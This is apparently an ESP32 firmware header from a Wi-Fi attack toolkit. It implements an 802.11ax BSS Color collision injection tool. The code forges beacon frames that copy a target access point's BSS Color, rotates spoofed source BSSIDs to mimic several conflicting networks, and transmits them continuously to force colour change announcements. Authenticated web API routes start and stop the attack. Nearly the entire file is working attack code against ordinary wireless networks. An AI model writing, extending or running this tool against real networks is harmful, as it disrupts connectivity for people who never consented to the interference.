#pragma once
// bss_color_inject.h — 802.11ax BSS Color collision injection.
// Injects beacon-like frames with the same BSS Color as a target AP to trigger
// BSS Color collision detection, forcing a color change announcement (CCA).
// Prefix: bci_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool bci_running = false;
static TaskHandle_t bci_task = nullptr;
static volatile uint32_t bci_errors = 0;
static uint8_t bci_bssid[6];
static uint8_t bci_ch = 0;
static uint32_t bci_sent = 0;
static uint8_t bci_target_color = 0;
static uint8_t bci_src_bssid[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};

static String bci_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// Minimal beacon frame that includes HE Operation element with same BSS Color
static size_t bci_build_collision_beacon(uint8_t *buf, uint8_t color) {
  uint8_t *p = buf;

  // Frame control: beacon (subtype 8)
  *p++ = 0x80;
  *p++ = 0x00;
  // Duration
  *p++ = 0x00;
  *p++ = 0x00;
  // RA: broadcast
  memset(p, 0xff, 6);
  p += 6;
  // TA = crafted BSSID
  memcpy(p, bci_src_bssid, 6);
  p += 6;
  // BSSID
  memcpy(p, bci_src_bssid, 6);
  p += 6;
  // Seq
  *p++ = 0x00;
  *p++ = 0x00;

  // Fixed fields: timestamp(8) + beacon interval(2) + capability(2)
  memset(p, 0, 8);
  p += 8;  // timestamp = 0
  *p++ = 0x64;
  *p++ = 0x00;  // 100 TU interval
  *p++ = 0x11;
  *p++ = 0x00;  // ESS + privacy

  // SSID (empty broadcast)
  *p++ = 0x00;
  *p++ = 0x00;

  // Supported Rates
  *p++ = 0x01;
  *p++ = 0x08;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8b;
  *p++ = 0x96;
  *p++ = 0x0c;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;

  // DS Parameter Set (channel)
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = bci_ch;

  // HE Operation element (Extension element ID 36)
  *p++ = 255;  // Element ID: Extension
  *p++ = 7;    // Length
  *p++ = 36;   // Extension ID: HE Operation

  // HE Operation Parameters (3 bytes)
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;

  // BSS Color Information byte: color (6 bits) + color_disabled(1) + partial_bss_color(1)
  *p++ = (color & 0x3f);  // same color as target, not disabled

  // Basic HE-MCS and NSS Set (2 bytes)
  *p++ = 0xff;
  *p++ = 0xff;

  return (size_t)(p - buf);
}

static void bci_run(void *) {
  uint8_t frame[256];
  bci_errors = 0;

  while (bci_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    // Rotate src BSSID each burst to simulate multiple conflicting APs
    bci_src_bssid[5]++;
    if (bci_src_bssid[5] == 0)
      bci_src_bssid[4]++;

    size_t n = bci_build_collision_beacon(frame, bci_target_color);
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
    if (err != ESP_OK)
      err = esp_wifi_80211_tx(WIFI_IF_STA, frame, n, false);

    if (err == ESP_OK)
      bci_sent++;
    else if (++bci_errors == 1)
      Serial.printf("[bss_color] TX: %s\n", esp_err_to_name(err));

    vTaskDelay(pdMS_TO_TICKS(100));  // beacon interval ~100ms
  }
  bci_task = nullptr;
  vTaskDelete(nullptr);
}

static bool bci_start(const String &q) {
  String bs = bci_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    bci_bssid[i] = (uint8_t)_b[i];

  String ch = bci_get(q, "ch");
  if (ch.length())
    bci_ch = (uint8_t)ch.toInt();
  String col = bci_get(q, "color");
  if (col.length())
    bci_target_color = (uint8_t)(col.toInt() & 0x3f);

  bci_sent = 0;
  bci_errors = 0;
  bci_running = true;
  xTaskCreate(bci_run, "bss_color_inj", 4096, nullptr, 5, &bci_task);
  return true;
}

static void bci_stop() {
  bci_running = false;
}

static void bci_routes() {
  extern WebServer server;
  server.on("/api/bss_color/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("bss_color_inject", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/bss_color/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("bss_color_inject");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/bss_color/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(bci_running ? 1 : 0) + ",\"sent\":" + String(bci_sent) +
                    ",\"color\":" + String(bci_target_color) + ",\"errors\":" + String(bci_errors) +
                    "}");
  });
}
